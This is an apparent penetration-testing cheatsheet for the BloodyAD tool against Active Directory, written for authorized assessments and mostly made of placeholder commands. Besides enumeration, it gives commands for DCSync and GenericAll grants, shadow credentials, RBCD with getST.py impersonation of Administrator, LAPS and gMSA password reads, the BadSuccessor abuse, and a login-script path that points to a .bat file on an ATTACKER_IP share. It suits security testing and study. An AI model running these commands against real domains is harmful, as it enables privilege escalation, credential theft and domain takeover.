# BloodyAD

Back to [Active Directory](README.md) | Related: [AD Enumeration](enumeration.md) | [NetExec](../services/netexec.md)

[BloodyAD](https://github.com/CravateRouge/bloodyAD) performs targeted LDAP and SAMR operations against a domain controller. It is useful for reading directory attributes and for abusing delegated permissions during an authorized Active Directory assessment.

> References: [BloodyAD notes - GenericWrite example](https://notes.incendium.rocks/pentesting-notes/windows-pentesting/tools/bloodyad#genericwrite-example) | [BloodyAD cheatsheet](https://sn0xs-organization.gitbook.io/notes/cheatsheets/bloodyad)

## Installation

Linux, isolated environment:

```bash
pipx install git+https://github.com/CravateRouge/bloodyAD
```

Kali Linux:

```bash
sudo apt install bloodyad -y
```

Windows binaries are available from the official [BloodyAD releases](https://github.com/CravateRouge/bloodyAD/releases).

## Authentication

Username and password:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' <ACTION>
```

Pass-the-Hash:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p ':<NT_HASH>' <ACTION>
```

Kerberos using the current ticket cache:

```bash
bloodyAD --host <DC_FQDN> -d '<DOMAIN>' -k <ACTION>
```

Specify the RC4 hash format explicitly:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' -f rc4 <ACTION>
```

## Domain Enumeration

### Users

Get all available attributes for a user:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get object '<TARGET_USER>'
```

Get critical attributes:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get object '<TARGET_USER>' \
  --attr name,distinguishedName,objectSid,description,memberOf,userAccountControl,adminCount
```

List all domain users:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get children --otype user
```

Alternative syntax:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get children 'DC=<DOMAIN>,DC=<TLD>' --type user
```

Check UAC flags:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get object '<TARGET_USER>' --attr userAccountControl
```

Check `userPrincipalName`:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get object '<TARGET_USER>' --attr userPrincipalName
```

### Groups

Get group membership for an object:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get object '<TARGET_OBJECT>' --attr memberOf
```

List group members:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get membership '<TARGET_GROUP>'
```

Alternative method:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get object '<TARGET_GROUP>' --attr member
```

List all domain groups:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get children --otype group
```

### Computers

List all computer accounts:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get children --otype computer
```

Alternative syntax:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get children 'DC=<DOMAIN>,DC=<TLD>' --type computer
```

### Organizational Units

List OUs and containers:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get children --otype container
```

Alternative syntax:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get children 'DC=<DOMAIN>,DC=<TLD>' --type container
```

### Trusts

List domain trusts:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get children --otype trustedDomain
```

### Domain Policy

Minimum password length:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get object 'DC=<DOMAIN>,DC=<TLD>' --attr minPwdLength
```

AD functional level:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get object 'DC=<DOMAIN>,DC=<TLD>' --attr msDS-Behavior-Version
```

Machine account quota:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get object 'DC=<DOMAIN>,DC=<TLD>' --attr ms-DS-MachineAccountQuota
```

Set the machine account quota:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  set object 'DC=<DOMAIN>,DC=<TLD>' ms-DS-MachineAccountQuota -v 10
```

## ACL and Permission Enumeration

Find objects where the current account has write access:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get writable --detail
```

Get an object's security descriptor:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get object '<TARGET_OBJECT>' --attr ntsecuritydescriptor --resolve-sd
```

Include deleted objects where permissions remain:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get writable --include-del
```

## Kerberos Attack Enumeration

Find Kerberoastable users:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get search \
  --filter '(&(samAccountType=805306368)(servicePrincipalName=*))' \
  --attr sAMAccountName
```

Extract only the usernames:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get search \
  --filter '(&(samAccountType=805306368)(servicePrincipalName=*))' \
  --attr sAMAccountName | grep sAMAccountName | cut -d ' ' -f 2
```

Find AS-REP roastable users:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get search \
  --filter '(&(userAccountControl:1.2.840.113556.1.4.803:=4194304)(!(UserAccountControl:1.2.840.113556.1.4.803:=2)))' \
  --attr sAMAccountName
```

## Password Operations

Change a user's password:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  set password '<TARGET_USER>' '<NEW_PASSWORD>'
```

Read a gMSA password:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get object '<GMSA_ACCOUNT>$' --attr msDS-ManagedPassword
```

Read LAPS passwords:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get search --filter '(ms-mcs-admpwdexpirationtime=*)' \
  --attr ms-mcs-admpwd,ms-mcs-admpwdexpirationtime
```

Alternative for a specific computer:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get object '<COMPUTER>$' --attr ms-Mcs-AdmPwd
```

## Group Membership Management

Add a member to a group:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  add groupMember '<GROUP>' '<MEMBER_TO_ADD>'
```

Remove a member from a group:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  delete groupMember '<GROUP>' '<MEMBER_TO_REMOVE>'
```

## ACL Exploitation

Grant `GenericAll`:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  add genericAll '<TARGET_DN>' '<TARGET_USER>'
```

Take ownership with `WriteOwner`:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  set owner '<TARGET_OBJECT>' '<NEW_OWNER>'
```

Grant DCSync rights:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  add dcsync '<TARGET_OBJECT>'
```

## User Account Control

Enable `DONT_REQ_PREAUTH` for AS-REP roasting:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  add uac '<TARGET_USER>' -f DONT_REQ_PREAUTH
```

Enable a disabled account by removing `ACCOUNTDISABLE`:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  remove uac '<TARGET_USER>' -f ACCOUNTDISABLE
```

Add `TRUSTED_TO_AUTH_FOR_DELEGATION`:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  add uac '<TARGET_USER>' -f TRUSTED_TO_AUTH_FOR_DELEGATION
```

## Kerberos Attacks

Add shadow credentials for PKINIT authentication:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  add shadowCredentials '<TARGET_USER>'
```

A PKINIT request is still required afterward to obtain a TGT.

Assign an SPN to make a user Kerberoastable:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  set object '<TARGET_USER>' servicePrincipalName -v 'cifs/<SERVICE>'
```

Remove an assigned SPN:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  remove object '<TARGET_USER>' servicePrincipalName
```

### Resource-Based Constrained Delegation

Configure RBCD when the controlled account can write to a target computer:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  add rbcd '<DELEGATE_TO>$' '<DELEGATE_FROM>$'
```

After configuration, the `DELEGATE_FROM` account can impersonate users on `DELEGATE_TO` through S4U2Proxy.

### GenericWrite to RBCD

A controlled user with `GenericWrite` over a computer account can abuse RBCD:

```bash
bloodyAD -d '<DOMAIN>' --host <DC_IP> \
  -u '<CONTROLLED_USER>' -p '<PASSWORD>' \
  add rbcd '<TARGET_COMPUTER>$' '<CONTROLLED_USER>'
```

```text
[+] <CONTROLLED_USER> can now impersonate users on <TARGET_COMPUTER>$ via S4U2Proxy
```

The delegation is only the setup step. Impersonation still requires an S4U2Proxy request, typically with Impacket's `getST.py`:

```bash
getST.py -spn cifs/<TARGET_HOST> -impersonate Administrator \
  -dc-ip <DC_IP> '<DOMAIN>/<CONTROLLED_USER>:<PASSWORD>'
```

Use the resulting ticket only within the authorized scope, and remove the delegation change during cleanup when the engagement allows it.

## Computer Account Operations

Create a computer account:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  add computer '<COMPUTER_NAME>' '<COMPUTER_PASSWORD>'
```

This requires available machine account quota, normally 10 per user by default.

BadSuccessor against a dMSA object on Windows Server 2025:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  add badSuccessor '<ATTACKER_DMSA>'
```

## Attribute Modification

Change `userPrincipalName`:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  set object '<TARGET_USER>' userPrincipalName -v '<NEW_UPN>@<DOMAIN>'
```

Change the `mail` attribute:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  set object '<TARGET_USER>' mail -v '<NEW_EMAIL>'
```

Set `altSecurityIdentities` for ESC14-style certificate attacks:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  set object '<TARGET_USER>' altSecurityIdentities \
  -v 'X509:<RFC822><EMAIL>@<DOMAIN>'
```

Set a login script path:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  set object '<TARGET_USER>' scriptpath \
  -v '\\<ATTACKER_IP>\<SHARE>\<SCRIPT>.bat'
```

## DNS Operations

Dump DNS records:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get dnsDump > dns_records.txt
```

Add a DNS record:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  add dnsRecord '<RECORD_NAME>' '<ATTACKER_IP>'
```

Check permissions first with `get writable --detail`.

Remove a DNS record:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  remove dnsRecord '<RECORD_NAME>' '<IP_ADDRESS>'
```

## Advanced Search

Custom LDAP search:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get search --filter '<LDAP_FILTER>' --attr <ATTRIBUTES>
```

Search with extended controls:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get search -c <OID_CONTROL> --filter '<FILTER>' --attr <ATTRIBUTES>
```

Example using controls for tombstoned objects:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' -k \
  get search \
  -c 1.2.840.113556.1.4.2064 \
  -c 1.2.840.113556.1.4.2065 \
  --filter '(isDeleted=TRUE)' \
  --attr name,objectSid,objectGuid
```

View search options:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get search -h
```

## Deleted Object Recovery

Check whether the current account can restore deleted objects:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get object 'DC=<DOMAIN>,DC=<TLD>' \
  --attr ntsecuritydescriptor --resolve-sd | grep -B3 'Reanimate-Tombstones'
```

Alternative check:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get writable --detail
```

Find deleted users:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get search \
  -c 1.2.840.113556.1.4.2064 \
  -c 1.2.840.113556.1.4.2065 \
  --filter '(isDeleted=TRUE)' \
  --attr name,objectSid,objectGuid
```

Restore a deleted object:

```bash
bloodyAD --host <DC_FQDN> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' -k \
  set restore '<IDENTIFIER>'
```

Supported identifiers include GUID, SID, distinguished name, and `sAMAccountName`.

## GPO Operations

Link a GPO to an object:

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  set object '<TARGET>$' GPLink \
  -v 'CN={<GPO_GUID>},CN=POLICIES,CN=SYSTEM,DC=<DOMAIN>,DC=<TLD>'
```

## Operational Notes

* Confirm the source object, target object, and permission before changing directory state.
* Prefer the least invasive operation that proves impact.
* Record the before-and-after state of every directory change.
* Remove RBCD, shadow credentials, SPNs, DNS records, and other test changes during cleanup where authorized.
* Use `-s` for LDAPS when an operation requires a secure channel.
* Verify command syntax with `bloodyAD <category> <command> -h` for the installed version.
* Do not publish credentials, hashes, or real domain data in these notes.
